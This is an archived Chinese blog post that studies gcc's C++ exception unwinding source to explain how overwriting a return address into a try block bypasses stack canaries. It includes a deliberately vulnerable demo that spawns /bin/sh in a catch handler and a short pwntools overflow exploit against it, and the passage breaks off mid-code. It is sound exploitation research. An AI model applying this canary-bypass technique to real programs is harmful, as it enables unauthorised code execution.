---
title: C++异常处理部分源码分析&&问题探究
author: ZIKH26
blog_name: ZIKH26's Blog
blog_url: https://zikh26.github.io/
source_url: https://zikh26.github.io/posts/f9d998fc.html
published_at: '2025-01-20'
archived_at: '2027-01-01'
category: 05-code-audit
tags:
- C++
- 源码调试&&分析
summary: 前言前几天在看雪上读了一篇关于 C++异常处理 的文章，写的通俗易懂，文章开始通过 demo 介绍了 try-catch 异常处理机制绕过 canary 检查。闲来无事也跟着 demo 做了一下，发现作者在原文中写到： 这里将返回地址填充成了
  backdoor() 函数里 try 代码块里的地址，它是一个范围，经测试能...
license: 版权归原作者所有
content_hash: sha256:cdc0f138c37a903aa73cae0665bb529bf8541be47839c36a25826f2f2f589f7e
---

> **原文标题**：C++异常处理部分源码分析&&问题探究
> **作者 / 博客**：ZIKH26（[ZIKH26's Blog](https://zikh26.github.io/)）
> **原文链接**：<https://zikh26.github.io/posts/f9d998fc.html>
> **发布日期**：2025-01-20 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 前言

前几天在看雪上读了一篇关于 **C++异常处理** 的[文章](https://bbs.kanxue.com/thread-284745.htm#msg_header_h3_7)，写的通俗易懂，文章开始通过 demo 介绍了 try-catch 异常处理机制绕过 canary 检查。闲来无事也跟着 demo 做了一下，发现作者在原文中写到：

> 这里将返回地址填充成了 `backdoor()` 函数里 **try 代码块**里的地址，它是一个范围，经测试能够成功利用的是一个**左开**右不确定的区间（x）

看到这里我不禁疑惑，这种简单的利用中也会存在 ~~玄学~~ 无法确定的东西吗？我对这个左开右不确定区间感到好奇，打算去研究一下，这个成功利用的区间到底是如何来的。

本文从 `gcc` 源码入手，去探究区间问题。随后还分析了 `try-catch` 异常处理机制中源代码是如何完成 **栈展开(Stack Unwinding)** 的**（本文为了避免出现过多非关键代码😶‍🌫️，因此删减了一些代码。但阅读中最好同时参考 gcc 源码，否则理解上可能有一些障碍）**。

## 区间问题探究

本文分析的 `gcc` 源码版本为 **11.4.0** ，下载命令 `wget https://ftp.gnu.org/gnu/gcc/gcc-11.4.0/gcc-11.4.0.tar.xz`

本文仅仅是在 **ve1kcon** 师傅写的 [分享一次 C++ PWN 出题经历——深入研究异常处理机制](https://bbs.kanxue.com/thread-284745.htm#msg_header_h3_3) 文章中进行了研究，所以 demo 也依然使用的是文章里开始的 demo。（避免调试的时候进函数的延迟绑定，可以再加编译命令 `-z now`），编译的环境是 `Ubuntu22.04` **GCC** 版本`11.4.0`。

```c
// exception.cpp
// g++ exception.cpp -o exc -no-pie -fPIC
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void backdoor()
{
    try
    {
        printf("We have never called this backdoor!");
    }
    catch (const char *s)
    {
        printf("[!] Backdoor has catched the exception: %s\n", s);
        system("/bin/sh");
    }
}

class x
{
public:
    char buf[0x10];
    x(void)
    {
        // printf("x:x() called!\n");
    }
    ~x(void)
    {
        // printf("x:~x() called!\n");
    }
};

void input()
{
    x tmp;
    printf("[!] enter your input:");
    fflush(stdout);
    int count = 0x100;
    size_t len = read(0, tmp.buf, count);
    if (len > 0x10)
    {
        throw "Buffer overflow.";
    }
    printf("[+] input() return.\n");
}

int main()
{
    try
    {
        input();
        printf("--------------------------------------\n");
        throw 1;
    }
    catch (int x)
    {
        printf("[-] Int: %d\n", x);
    }
    catch (const char *s)
    {
        printf("[-] String: %s\n", s);
    }
    printf("[+] main() return.\n");
    return 0;
}
```

对于ve1kcon师傅提到的 **第二种利用方式** ，我编写了 EXP如下。

```py
from pwn import *
context.log_level='debug'

p = process("./demo")
payload = b"a"*0x30+p64(0x404070)+p64(0x401297)
p.send(payload)
p.interactive()
```

显然 `0x401297` 是劫持的返回地址，而 `0x404070` 填充的是 `rbp`（任意能够解引用的指针都可以）。通过不断修改劫持的返回地址，能够发现能够正常执行后门函数的地址区间为 [0x401293-0x401297]。除此之外，填充其它地址都会报错 `terminate called after throwing an instance of 'char const*'`。即使在这个返回地址的位置写入一个非法内存地址，程序也并不会因此发生段错误。尽管现在通过测试得到了区间，但为了搞明白这个区间具体是怎么得到的，下面来分析源码。

### 探索区间

具体针对区间做检查的函数是 `__gxx_personality_v0` ，它位于 `libstdc++-v3/libsupc++/eh_personality.cc` 文件。下面删减了大量代码，后面讨论栈展开过程时会再具体分析。

```c
#define PERSONALITY_FUNCTION	__gxx_personality_v0
PERSONALITY_FUNCTION (int version,
		      _Unwind_Action actions,
		      _Unwind_Exception_Class exception_class,
		      struct _Unwind_Exception *ue_header,
		      struct _Unwind_Context *context)

  lsda_header_info info;
  const unsigned char *language_specific_data;
  const unsigned char *action_record;
  const unsigned char *p;
  _Unwind_Ptr landing_pad, ip;
  int handler_switch_value;
  void* thrown_ptr = 0;
  bool foreign_exception;
  int ip_before_insn = 0;

......

  p = parse_lsda_header (context, language_specific_data, &info);
  info.ttype_base = base_of_encoded_value (info.ttype_encoding, context);

  ip = _Unwind_GetIPInfo (context, &ip_before_insn);
  if (! ip_before_insn)
    --ip;
  landing_pad = 0;
  action_record = 0;
  handler_switch_value = 0;

  while (p < info.action_table)
    {
      _Unwind_Ptr cs_start, cs_len, cs_lp;
      _uleb128_t cs_action;

      p = read_encoded_value (0, info.call_site_encoding, p, &cs_start);
      p = read_encoded_value (0, info.call_site_encoding, p, &cs_len);
      p = read_encoded_value (0, info.call_site_encoding, p, &cs_lp);
      p = read_uleb128 (p, &cs_action);

      if (ip < info.Start + cs_start)
	p = info.action_table;
      else if (ip < info.Start + cs_start + cs_len)
	{
	  if (cs_lp)
	    landing_pad = info.LPStart + cs_lp;
	  if (cs_action)
	    action_record = info.action_table + cs_action - 1;
	  goto found_something;
	}
    }
```

`_Unwind_GetIPInfo` 函数根据 `context`（context和fs结构体介绍在[文末](####current%E5%92%8Cfs%E7%BB%93%E6%9E%84%E4%BD%93%E5%88%86%E6%9E%90%E5%8F%8A%E5%81%8F%E7%A7%BB%E9%87%8F%E8%A1%A8%E6%A0%BC)）获取 `ip` 和 `ip_before_insn`。

```c
inline _Unwind_Ptr
_Unwind_GetIPInfo (struct _Unwind_Context *context, int *ip_before_insn)
{
  *ip_before_insn = _Unwind_IsSignalFrame (context);
  return (_Unwind_Ptr) context->ra;
}
```

`_Unwind_GetIPInfo` 函数通过 `context->ra` 返回 `ip`（也就是当前函数的返回地址），以上面 `demo` 和 `exp` 为例，此处的 `ip` 应该是 `0x401297`。而 `ip_before_insn` 表示当前帧（context）是否为信号帧，如果不为信号帧， `ip_before_insn` 的值就为 `0`。这里并不是信号帧，通过调试也能看出。（正常情况下这里调试时没有函数符号的，需要重新编译一份有符号信息的 `libgcc_s.so.1` 库。当然了，没有符号也可以参考 so 库的二进制文件和源码来定位函数）

![image-20241221212224504](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/image-20241221212224504.png)

大部分情况下 `ip_before_insn` 都为 `0` ，这样 `ip` 就会减一。但为什么要 `--ip`？如果一个指令的长度不为一字节，即使回退一字节也回不到上一条指令的起始地址。

```c
if (! ip_before_insn)
  --ip;
```

为了更好理解为什么要 `--ip`，我们来看下面的例子，这里的 `try` 范围是 **[0x401305,0x401314] **，其中在 `0x401305` 处调用了 `func1`（其中的调用链为 `main->func1->func2->func3`，在 `func3` 中有 `throw`，其源码在 [下文](##C++%E5%BC%82%E5%B8%B8%E5%A4%84%E7%90%86%E6%A0%88%E5%B1%95%E5%BC%80%E6%BA%90%E7%A0%81%E5%88%86%E6%9E%90)，这里不需要看源码）。当栈展开执行到 `func1` 的返回地址 `0x40130A` 处，如果没有 `--ip` 则会检测 `0x40130A` 是否位于合法区间。但此时地址 `0x40130A` 已经是抛出异常指令代码（异常是在 `func1` 函数中抛出的）的下一条指令了，它并不是实际抛出异常的指令，**尽管这里抛出异常的下一条指令也位于 `try` 的范围中**。

```
.text:0000000000401305 ;   try {
.text:0000000000401305                 call    _Z5func1v       ; func1(void)
.text:000000000040130A ; ---------------------------------------------------------------------------
.text:000000000040130A                 lea     rax, aItIsFunc1After ; "it is func1 after"
.text:0000000000401311                 mov     rdi, rax        ; s
.text:0000000000401314                 call    _puts
.text:0000000000401314 ;   } // starts at 401305
```

我们来看一个更极端的情况，在下面的第一个函数 `func3` 中 `call ___cxa_throw` 指令会抛出异常，它的地址是 `0x4012D3`。可这个地址恰好是 `func3` 函数的最后一条指令，在执行 `call ___cxa_throw` 时压栈会将下一条指令 `endbr64`（该指令是 `func2` 函数的），也就是 `___cxa_throw` 函数的返回地址为 `0x4012D8`。若 `func3` 函数中有 `try`，无论如何位于 `func2` 里的 `0x4012D8` 地址也不会出现在 `try` 的区域 。可谁能保证抛出异常的指令不会是当前函数的最后一条指令呢，**因此将返回地址(IP)减一就是最好的解决方案** 。抛出异常指令的返回地址减一，一定是落在了抛出异常指令的范围内。异常展开表（LSDA、call-site表）是基于指令地址范围匹配的，只需确保IP重新落回那个指令的区间内，就能正确匹配到相应的call-site entry。

```
.text:00000000004012A5 ; __unwind {
......
.text:00000000004012D0                 mov     rdi, rax        ; void *
.text:00000000004012D3                 call    ___cxa_throw
.text:00000000004012D3 ; } // starts at 4012A5
.text:00000000004012D3 _Z5func3v       endp
.text:00000000004012D3
.text:00000000004012D8 ; void __noreturn func2(void)
.text:00000000004012D8                 endbr64
.text:00000000004012DC                 push    rbp
.text:00000000004012DD                 mov     rbp, rsp
.text:00000000004012E0                 call    _Z5func3v       ; func3(void)
.text:00000000004012E0 _Z5func2v       endp
```

简单总结一下 `--ip` 的问题，我觉得异常处理需要检查的是抛出异常的指令，而 `ip = _Unwind_GetIPInfo (context, &ip_before_insn);` 获取的是抛出异常的下一条指令（其返回地址），为了检测区间一定正确，必须减去一个字节使得 `IP` 仍然属于抛出异常的那条指令范围。

下面来到了区间检查的代码处，这个 `p` 指针是 `parse_lsda_header` 函数的返回值，其指向了解析 `LSDA` 头部信息后的剩余数据指针（也就是`Call Site Table`）。因此 `read_encoded_value (0, info.call_site_encoding, p, &cs_start)` 就是从 `Call Site Table` 里面读取 `cs_start`，另外的 `cs_len`、`cs_lp` 同理。

```c
  while (p < info.action_table)
    {
      _Unwind_Ptr cs_start, cs_len, cs_lp;
      p = read_encoded_value (0, info.call_site_encoding, p, &cs_start);
      p = read_encoded_value (0, info.call_site_encoding, p, &cs_len);
      p = read_encoded_value (0, info.call_site_encoding, p, &cs_lp);
      if (ip < info.Start + cs_start)
	p = info.action_table;
      else if (ip < info.Start + cs_start + cs_len)
	{
......
	  goto found_something;
	}
    }
```

但需要注意的是，在调试的时看不到 `read_encoded_value` 函数。因为使用了 `inline` 关键词修饰，只能看到展开的 `read_encoded_value_with_base` 和 `base_of_encoded_value` 函数（无符号）。

```c
static inline const unsigned char *
read_encoded_value (struct _Unwind_Context *context, unsigned char encoding,
		    const unsigned char *p, _Unwind_Ptr *val)
{
  return read_encoded_value_with_base (encoding,
		base_of_encoded_value (encoding, context),
		p, val);
}
```

结合库文件 `libstdc++` 配合参数特征能分辨出来下图中的 `0x7ffff7cad780` 是 `base_of_encoded_value` ，而 `0x7ffff7cad4e0` 则是 `read_encoded_value_with_base` 。

![image-20241221212329979](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/image-20241221212329979.png)

为了避免图片太多，这里直接给出三次 `read_encoded_value` 函数执行后的调试结果。

| 字段 | 含义 | 值 |
| --- | --- | --- |
| **cs_start** | try的起始地址距离当前函数的偏移 | 0x1c |
| **cs_len** | try的范围 | 0x05 |
| **cs_lp** | catch的起始地址距离当前函数的偏移 | 0x23 |

那么确定 `IP` 的具体范围，只需要再获得 `info.Start` 即可。阅读源码得知 `info.Start` 就是 `context->bases.func`（含义是当前帧的函数起始地址）。此时因为替换了原本的返回地址为 `backdoor` 地址，导致栈展开保存上下文信息时的返回地址也更新为了 `backdoor` ，所以当前帧的函数起始地址就成了 `0x401276(backdoor)`。

![image-20241221211125729](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/image-20241221211125729.png)

再来看下面的检查，带入上面得到的数据，实际上就是  `info.Start + cs_start<= IP < info.Start + cs_start + cs_len`。 `info.Start + cs_start` 求解的是当前函数 `try` 的起始地址， `cs_len` 则是 `try` 区间的实际长度。所以正常来说检查的抛出异常代码的返回地址范围就是 `try` 的区间，即 `[0x401292,0x401297)`， 但因为存在 `--ip` 所以变成了(0x401292,0x401297] 。

```c
      if (ip < info.Start + cs_start)
	p = info.action_table;
      else if (ip < info.Start + cs_start + cs_len)
	{
......
	  goto found_something;
	}
```

### 意外产生新的区间

上述获取 `Call Site Table` 中数据时，除了调试可以看到之外，还可以使用命令 `readelf -x .gcc_except_table ./demo`，能够获取 `.gcc_except_table` 节里面的数据，`LSDA` 就位于这个节中。`LSDA Header` 截止于 `0x4022b0`。因此 `read_encoded_value` 读取的 `cs_start` 、`cs_len` 、`cs_lp` 也就是下面的 `1c` `05` `23`，这一点在运行时就已经确定。

```
zikh@Pwner-machine:~/Desktop/tmp$ readelf -x .gcc_except_table  ./demo
Hex dump of section '.gcc_except_table':
  0x004022ac ff9b1901 111c0523 01300500 00571472 .......#.0...W.r
  0x004022bc 00840105 00000100 4c1d0000 ffff010a ........L.......
  0x004022cc 377ace01 00e70105 00000000 ff9b2901 7z............).
  0x004022dc 190d3b61 03522700 009a0105 d70100c8 ..;a.R'.........
  0x004022ec 0105ee01 00e9011c 00000200 017d0000 .............}..
  0x004022fc 141d0000 181d0000                   ........
```

值得一提的是，如果第一次针对 `IP` 的区间检查没有通过，`while` 循环会再来一轮。那么除去一个字节的 `cs_action`，下一轮的 `cs_start` 、`cs_len` 、`cs_lp` 分别为 `30` `05` `00`。可以发现在  `info.Start` 没有改变的情况下，此时产生了一个新的区间，那如果劫持返回地址满足这个区间能否跳转？

通过分析源代码是不行的，因为 `cs_lp` 取到的是 `0x0`，导致 `landing_pad` 是 `0`，触发了代码  `if (found_type == found_nothing) CONTINUE_UNWINDING;` 跳过了本次 `__gxx_personality_v0` 表示什么都没有搜索到。之后在 `_Unwind_RaiseException` 函数中继续更新 `context` 发现已经到了栈的最外层了依然没有找到 `handler` ，该函数返回并触发最后的 `std::terminate ();`。

### 初步分析的总结

最终再说回 C++异常处理绕过 `canary`，通过溢出的手段篡改了正常的函数返回地址。但因为 `throw` 抛出异常后，剩下的指令都不会再执行了，包括检查 `canary` 的代码，同样也不会通过 `ret` 的方式劫持到 `backdoor` 中。但是因为抛出异常后，会根据 **CFI** 和 **FDE** 进行栈展开。在这期间程序误把填充的 `backdoor` 地址当成栈展开的一个函数结点，并且 `__gxx_personality_v0` 还在这个函数结点中发现了十分合适的 `handler`，经过返回地址区间检查无误后，将执行流以及抛出异常时的上下文状态一起传送至了 `backdoor` 的 `catch` 部分。当然，上面举例的 `demo` 足够特殊，`catch` 出来正好就是个 `system("/bin/sh")`，否则这才是一个漏洞利用的开始😭。

总结 **ve1kcon** 师傅提到的第二种利用方式。首先可以控制栈里存放正常的函数返回地址，其次要跳转到的代码位置要位于 `try` 区间（设 `try` 起始地址为 `X`，那么代码地址必须位于 `(x,end(x)]`），最关键的是只能跳转到 `catch` 的代码且 `catch` 的类型还需要一致。而这仅仅是能劫持程序的执行流，并不意味着可以稳定后续控制。

## C++异常处理栈展开源码分析

当上面的区间问题分析过之后，对于为什么溢出劫持掉返回地址就能完成指定代码跳转这个问题并没有探究。正常溢出利用是通过衔接 `ret` 指令（ `pop rip` 弹出栈顶的指针作为下一条指令执行）控制执行流，而在上面总结中也简单提到了异常处理中篡改返回地址改变执行流是因为栈展开时到 `backdoor` 里也匹配到了一个 `catch`。

但我觉得这些还不够，程序到底是根据什么信息进行的栈展开？ 为什么将返回地址改成 `backdoor+33` ，`info.Start` 就变成了 `backdoor`？`__gxx_personality_v0` 函数在异常处理中起到了什么作用？在抛出异常后，栈展开具体是怎么做的？

为了搞清楚这些，我对 `__cxa_throw` 函数源码进行了分析（对一些源码进行了删减，如有需要请自行查看完整源码）。为了观察多次的栈展开，下面的演示将使用新的程序 `unwind`。

```c
//g++ unwind.cpp  -o unwind -no-pie -fPIC -z now -g
#include<stdio.h>
#include<stdlib.h>
void backdoor()
{
    try
    {
        printf("We have never called this backdoor!");
    }
    catch (const char *s)
    {
        printf("[!] Backdoor has catched the exception: %s\n", s);
        system("/bin/sh");
    }
}

void func3()
{
	throw "emmmmm";
	puts("it is throw after");
}

void func2()
{
	func3();
}

void func1()
{
	func2();
}

int main()
{
	try
	{
		func1();
		puts("it is func1 after");
	}
	catch(const char * str)
	{
		puts("it is catch");
	}
	return 0;
}
```

在 `__cxa_throw` 函数（定义在 `libstdc++-v3/libsupc++/eh_throw.cc`）开始进行了初始化异常处理的元数据，并准备好异常对象用于栈展开和异常捕获过程。`_Unwind_RaiseException` 函数**进行了具体栈展开操作**，如果在此期间遇到了某些错误，则会调用 `std::terminate` 函数终止程序。

```c
extern "C" void
__cxxabiv1::__cxa_throw (void *obj, std::type_info *tinfo,
			 void (_GLIBCXX_CDTOR_CALLABI *dest) (void *))
{
  PROBE2 (throw, obj, tinfo);

  __cxa_eh_globals *globals = __cxa_get_globals ();
  globals->uncaughtExceptions += 1;
  // Definitely a primary.
  __cxa_refcounted_exception *header =
    __cxa_init_primary_exception(obj, tinfo, dest);
  header->referenceCount = 1;

......
  _Unwind_RaiseException (&header->exc.unwindHeader);
  // Some sort of unwinding error.  Note that terminate is a handler.
  __cxa_begin_catch (&header->exc.unwindHeader);
  std::terminate ();
}
```

`_Unwind_RaiseException` 函数进行栈展开的策略分为了**搜索阶段 (Phase 1: Search**) 和 **清理阶段(Phase 2: Clean)** 。

搜索阶段：从抛出异常的函数开始检测当前函数（本文提到的当前函数表示cur_context所描述的函数）是否存在 `catch` 或者 `cleanup`（当前函数的收尾工作，比如当前函数中某实例的析构函数需要执行）。如果 `catch` 和 `cleanup` 都没有，就会通过 `uw_frame_state_for` 和 `uw_update_context` 函数回退到上一级函数（cur_context所描述的函数的父函数），将上一级函数上下文信息更新到 `cur_context` 中继续判断，直至遇到了 `catch` 或者 `cleanup` ，调用  `personality routine`（在本文中指的是 `__gxx_personality_v0` 函数）判断具体遇到的是哪种情况。如果遇到了 `cleanup` 不会处理，如果遇到的是 `catch` 并通过检查后，`__gxx_personality_v0` 返回 `_URC_HANDLER_FOUND` 表示已经在这一层找到了 `handler`。倘若经过多次栈回退，已经到了最高层函数依然没有找到 `catch` 那么 `_Unwind_RaiseException` 则 `_Unwind_RaiseException` 函数返回 `_URC_END_OF_STACK`。

清理阶段：`_Unwind_RaiseException_Phase2` 基于 `Phase 1` 找到的 `handler` 信息，从 `this_context`（初始位置）开始真正展开栈，把各层次对象析构掉（如果有`cleanup` ），并在目标 `handler` 处停止。如果在这个过程中出现问题，它会返回相应的错误码。正常情况下如果一切顺利返回`_URC_INSTALL_CONTEXT`，表示已找到 `handler` ，需要 `uw_install_context` 来切换程序上下文和实际执行流到 `handler`。

```c
_Unwind_Reason_Code LIBGCC2_UNWIND_ATTRIBUTE
_Unwind_RaiseException(struct _Unwind_Exception *exc)
{
  struct _Unwind_Context this_context, cur_context;
  _Unwind_Reason_Code code;
  unsigned long frames;

  /* Set up this_context to describe the current stack frame.  */
  uw_init_context (&this_context);
  cur_context = this_context;

  /* Phase 1: Search.  Unwind the stack, calling the personality routine
     with the _UA_SEARCH_PHASE flag set.  Do not modify the stack yet.  */
  while (1)
    {
      _Unwind_FrameState fs;

      /* Set up fs to describe the FDE for the caller of cur_context.  The
	 first time through the loop, that means __cxa_throw.  */
      code = uw_frame_state_for (&cur_context, &fs);

      if (code == _URC_END_OF_STACK)
	/* Hit end of stack with no handler found.  */
	return _URC_END_OF_STACK;

      if (code != _URC_NO_REASON)
	/* Some error encountered.  Usually the unwinder doesn't
	   diagnose these and merely crashes.  */
	return _URC_FATAL_PHASE1_ERROR;

      /* Unwind successful.  Run the personality routine, if any.  */
      if (fs.personality)
	{
	  code = (*fs.personality) (1, _UA_SEARCH_PHASE, exc->exception_class,
				    exc, &cur_context);
	  if (code == _URC_HANDLER_FOUND)
	    break;
	  else if (code != _URC_CONTINUE_UNWIND)
	    return _URC_FATAL_PHASE1_ERROR;
	}

      /* Update cur_context to describe the same frame as fs.  */
      uw_update_context (&cur_context, &fs);
    }

  /* Indicate to _Unwind_Resume and associated subroutines that this
     is not a forced unwind.  Further, note where we found a handler.  */
  exc->private_1 = 0;
  exc->private_2 = uw_identify_context (&cur_context);

  cur_context = this_context;
  code = _Unwind_RaiseException_Phase2 (exc, &cur_context, &frames);
  if (code != _URC_INSTALL_CONTEXT)
    return code;

  uw_install_context (&this_context, &cur_context, frames);
}
```

可以看到上面 `_Unwind_RaiseException` 做了很多事情，为了方便具体是如何完成搜索和清理过程的，我们将代码拆开来看。

### Phase 1

对于程序而言，运行到任一时刻也只有一套寄存器（这里称之为硬件寄存器）。之所以栈回溯能完成是因为模拟出了一套存储上下文信息的结构 `cur_context`。现在的调用链是 `main->func1->func2->func3` ，在我们提到栈展开回溯函数调用 `func3->func2->func1->main` 的时候，自始至终改变的都是 `cur_context` 这样一套结构体。

栈回退的本质，找到当前函数（`cur_context` 在描述哪个帧，哪个就是当前函数）的返回地址。栈回退以 `uw_update_context` 和 `uw_frame_state_for` 函数共同完成。首先用 `uw_frame_state_for` 解析 `FDE` 和 `CIE` 生成 `fs` 结构体，接着调用 `uw_update_context` 函数，借助 `fs` 结构体和原 `current` 中的寄存器值更新出新的 `CFA`，再用 `CFA` 和 `fs` 更新出新的 `current` 中的寄存器值，包括函数返回地址。当遇到一个函数中存在 `cleanup` 或者 `handler` 时，就进入 `personality` 函数进行具体判断，直到找到 `handler`，至此第一阶段结束。

#### uw_update_context函数

`uw_update_context` 函数（定义在 `libgcc/unwind-dw2.c`）就是对 `uw_update_context_1` 的封装，最后又更新了 `context->ra`。

```c
static void
uw_update_context (struct _Unwind_Context *context, _Unwind_FrameState *fs)
{
  uw_update_context_1 (context, fs);
  if (fs->regs.reg[DWARF_REG_TO_UNWIND_COLUMN (fs->retaddr_column)].how
      == REG_UNDEFINED)
    context->ra = 0;
  else
    {
      void *ret_addr;
#ifdef MD_DEMANGLE_RETURN_ADDR
      _Unwind_Word ra = _Unwind_GetGR (context, fs->retaddr_column);
      ret_addr = MD_DEMANGLE_RETURN_ADDR (context, fs, ra);
#else
      ret_addr = _Unwind_GetPtr (context, fs->retaddr_column);
#endif
      context->ra = __builtin_extract_return_addr (ret_addr);
    }
}
```

`uw_update_context_1` 函数用来恢复当前函数上下文。此处明确一个概念，假设当前的函数是 `callee` ，那么其调用者为 `caller`。此处说的恢复指的是将 `callee` 的上下文更新为 `caller` 的上下文。恢复上下文的原理其实很简单，就是根据一个基址寄存器加上一个偏移寻找到要恢复的值。这个基址寄存器被称为 CFA（Canonical Frame Address.标准栈帧地址）。

`uw_update_context_1`函数第一行代码是 `struct _Unwind_Context orig_context = *context` 将 `context` 做一个原始备份，存储在栈中局部变量 `orig_context`。看反汇编后的代码可以很直观的发现有备份操作。

![image-20250111160302818](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/f444319343cd4d76.png)

`CFA` 的生成代码如下，先根据 `fs->regs.cfa_how` 获取 `CFA` 的生成方式，以 `CFA_REG_OFFSET` 为例。 在 `fs` 结构体中获取 `regs.cfa_reg` 寄存器编号，通过 `_Unwind_GetPtr` 函数从 `orig_context` 结构体根据寄存器编号拿到寄存器的实际值，再加上 `fs` 结构体中 `cfa_offset` 字段得到最终 `cfa`。

```c
  switch (fs->regs.cfa_how)
    {
    case CFA_REG_OFFSET:
      cfa = _Unwind_GetPtr (&orig_context, fs->regs.cfa_reg);
      cfa += fs->regs.cfa_offset;
      break;
......
    }
context->cfa = cfa;
```

调试验证，下面是 `fs` 结构体各字段。

![b704d90d0a9ef310b089d17b4edc8bf5](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/9de1d147182077b9.png)

下面是 `orig_context` 结构体各字段（查看 `context` 结构体会计算出错）。因为 `fs` 结构体中 `regs.cfa_reg` 为 `7`，所以 `_Unwind_GetPtr (&orig_context, fs->regs.cfa_reg)` 的返回值应该是下图偏移 `7` 处经过解引用后的指针 `0x7fffffffdca0`。根据上图得知 `fs` 结构体中 `regs.cfa_offset` 为 `0x20`，因此最终的 `cfa` 应该是 `0x7fffffffdca0+0x20=0x7fffffffdcc0`。

![image-20250111160629246](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/c2261b0c4fab4c5a.png)

生成 `CFA` 的三条关键汇编代码和`context->cfa = cfa` 执行后 `context` 结构体如下。

```
<uw_update_context_1+382>    mov    rax, qword ptr [rsp + 0x20]
<uw_update_context_1+387>    add    r11, qword ptr [rax + 0x128]
<uw_update_context_1+505>    mov    qword ptr [r14 + 0x90], r11
```

![image-20250111161407818](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/c596a07d5726dea4.png)

生成 `CFA` 之后，开始恢复 `cur_context` 中寄存器。`fs->regs.reg[i].how` 描述了每个寄存器（`reg` 数组元素）在当前帧状态下的 **保存方式**。下面以 `REG_SAVED_OFFSET` 为例，其寄存器的值以偏移量的形式保存在栈帧中，具体的偏移量存储在 `loc.offset` 字段中，所以该寄存器值恢复就是用 `CFA+loc.offset`。

```c
  for (i = 0; i < __LIBGCC_DWARF_FRAME_REGISTERS__ + 1; ++i)
    switch (fs->regs.reg[i].how)
      {
      case REG_UNSAVED:
      case REG_UNDEFINED:
	break;
      case REG_SAVED_OFFSET:
	_Unwind_SetGRPtr (context, i,
			  (void *) (cfa + fs->regs.reg[i].loc.offset));
	break;
......
      }
```

注意上面的代码，虽然遍历了所有寄存器，但是否恢复值取决于 `fs->regs.reg[i].how`，如果为 `REG_UNSAVED` 则意味着不会恢复该寄存器的值。以下面图片展示的 `fs` 结构体为例，来分析一下 `RIP` 寄存器最终的值。首先在偏移 `0x20` 的位置表示的是 `RIP` 的 `reg`结构中 `loc` 和 `how`字段。`how` 为 `REG_SAVED_OFFSET`，因此根据上面的计算方法 `RIP= CFA + offset`，这里的 `offset` 是 `-8(0xfffffffffffffff8)`。

![b704d90d0a9ef310b089d17b4edc8bf5](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/9de1d147182077b9.png)

上文提到 `CFA` 为 `0x7fffffffdcc0`，因此 `RIP` 实际应该还原成 `0x7fffffffdcb8` 指向的数据。下图为 `uw_update_context_1` 函数执行结束后，寄存器恢复后的值。在偏移为 `0x10` 的位置是 `reg[RIP]`。

![image-20250111230517427](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/image-20250111230517427.png)

在 `uw_update_context_1` 执行后，通过 `fs->retaddr_column` 辅助确定当前帧的返回地址。`retaddr_column` 描述了返回地址所在的列，表示在寄存器保存状态中，哪个位置保存了返回地址。

```c
ret_addr = _Unwind_GetPtr (context, fs->retaddr_column);
context->ra = __builtin_extract_return_addr (ret_addr);
```

在 `_Unwind_GetPtr` 中的调用是将 `fs->retaddr_column` 作为 `index` 从 `context->reg[]` 数组中取值。通过调试发现 `fs->retaddr_column` 一直是 `0x10`（`reg[0x10]` 是 `RIP`）。所以每一轮 `uw_update_context` 更新的 `context->ra` 都源于被刷新后的 `context->reg[RIP]`。

```c
static inline void *
_Unwind_GetPtr (struct _Unwind_Context *context, int index)
{
  return (void *)(_Unwind_Ptr) _Unwind_GetGR (context, index);
}

_Unwind_GetGR (struct _Unwind_Context *context, int regno)
{
    ......
    index = DWARF_REG_TO_UNWIND_COLUMN (regno);
    val = context->reg[index];
    return _Unwind_Get_Unwind_Word (val);
}
```

调试如下，此时的 `context->reg[0x10]` 已经刷新，但还没有赋值给 `context->ra`。

![image-20250111231122844](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/image-20250111231122844.png)

在这里已经能看到 `context->reg[0x10]` 经过一次解引用后更新给了 `context->ra`。

![image-20250111231200125](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/image-20250111231200125.png)

#### uw_frame_state_for函数

`uw_frame_state_for` 函数（定义在 `libgcc/unwind-dw2.c`）的核心功能是根据 `DWARF` 调试信息（CIE 和 FDE），解析栈帧的状态信息（在编译后就已经固定），对 `fs` 结构体进行赋值。 `cur_context` 的更新并不在该函数。该函数先通过 `_Unwind_Find_FDE` 查找 `FDE` ，再根据 `FDE` 找到 `CIE` 。对于这个函数我们只需要搞清楚程序是怎么判断出当前帧需要进入 `persionaly` 函数的即可，至于 `FDE` 和 `CIE` 是怎么被找到的以及 `fs` 结构体如何借助它们还原各字段信息，这些并不重要。因为 `fs` 结构体本身就是为了恢复 `cur_context` 服务的，关注如何恢复 `cur_context` 并向上级函数回溯才是本文要记录的。

```c
static _Unwind_Reason_Code
uw_frame_state_for (struct _Unwind_Context *context, _Unwind_FrameState *fs)
{
  const struct dwarf_fde *fde;
  const struct dwarf_cie *cie;
  const unsigned char *aug, *insn, *end;

  memset (fs, 0, sizeof (*fs));
  context->args_size = 0;
  context->lsda = 0;

  if (context->ra == 0)
    return _URC_END_OF_STACK;

  fde = _Unwind_Find_FDE (context->ra + _Unwind_IsSignalFrame (context) - 1,
			  &context->bases);
......
  fs->pc = context->bases.func;
  cie = get_cie (fde);
  insn = extract_cie_info (cie, context, fs);
......
  return _URC_NO_REASON;
}
```

在 `extract_cie_info` 函数中获取了 `CIE` 的 `Augmentation` 字段，以遍历 `Augmentation` 的方式判断里面是否含有字符 `P`，如果存在 `P` 则表示当前函数中存在 `cleanup` 或者 `catch`，将 `personality` 函数指针赋值给 `fs` 结构体里面的 `personality` 字段。

```c
static const unsigned char *
extract_cie_info (const struct dwarf_cie *cie, struct _Unwind_Context *context,
		  _Unwind_FrameState *fs){
     const unsigned char *aug = cie->augmentation;
     ......
       while (*aug != '\0')
    {
